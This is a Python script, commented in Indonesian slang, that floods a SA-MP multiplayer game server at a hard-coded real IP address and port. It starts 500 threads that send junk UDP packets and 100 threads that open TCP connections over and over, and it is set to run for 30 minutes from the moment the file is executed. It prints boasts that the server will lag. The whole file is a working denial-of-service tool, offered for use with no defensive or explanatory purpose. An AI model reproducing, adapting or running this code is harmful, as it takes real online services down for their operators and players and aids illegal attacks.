import socket
import threading
import random
import time

class SAMP_STEALTH_DDOS:
    def __init__(self):
        self.target_ip = "104.234.180.52"  # IP target lu
        self.target_port = 26004  # Port SA-MP target
        self.thread_count = 500
        self.packet_count = 0
        self.delay = 0.1
        
        self.payloads = [
            b"\x53\x41\x4D\x50" + b"\x00" * 64,
            b"\xFF" * 128,
            b"\x00" * 256,
            b"\x41" * 512,
        ]
    
    def slow_flood(self):
        while True:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                payload = random.choice(self.payloads)
                
                sock.sendto(payload, (self.target_ip, self.target_port))
                self.packet_count += 1
                sock.close()
                
                time.sleep(self.delay)
                
            except Exception as e:
                pass
    
    def stable_attack(self):
        while True:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(2)
                sock.connect((self.target_ip, self.target_port))
                sock.close()
                time.sleep(0.5)
            except:
                time.sleep(1)
    
    def start_stealth_mode(self, duration=1800):
        print(f"🎭 MULAI STEALTH ATTACK KE {self.target_ip}:{self.target_port}")
        print(f"🐢 {self.thread_count} THREAD DENGAN DELAY {self.delay}s")
        print("⚡ TARGET: 104.234.180.52:26004")
        
        start_time = time.time()
        
        for i in range(self.thread_count):
            thread = threading.Thread(target=self.slow_flood)
            thread.daemon = True
            thread.start()
        
        for i in range(100):
            thread = threading.Thread(target=self.stable_attack)
            thread.daemon = True
            thread.start()
        
        while time.time() - start_time < duration:
            time.sleep(10)
            current_time = int(time.time() - start_time)
            print(f"📊 Progress: {current_time}s | Packets: {self.packet_count} | Target: {self.target_ip}")
        
        print("✅ STEALTH ATTACK SELESAI! SERVER 104.234.180.52 PASTI LAG!")
        print(f"📈 TOTAL PACKETS: {self.packet_count}")

# LANGSUNG JALANIN KE TARGET LU
stealth = SAMP_STEALTH_DDOS()
stealth.start_stealth_mode(1800)  # 30 menit serangan ke 104.234.180.52